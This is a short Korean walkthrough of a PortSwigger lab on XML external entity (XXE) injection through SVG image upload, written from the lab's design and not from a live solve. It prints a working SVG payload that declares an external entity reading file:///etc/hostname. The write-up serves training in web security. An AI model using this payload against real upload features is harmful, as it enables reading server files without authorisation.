# 이미지 파일 업로드를 통한 XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

이미지 업로드(SVG)가 XML 파싱된다. SVG 안에 XXE.

## 풀이

```
<?xml version="1.0"?>
<!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

업로드 후 렌더된 이미지/응답에서 값 확인.

## 포인트

- 이미지 포맷(SVG, 일부 문서)이 XML 기반이면 XXE 가능.
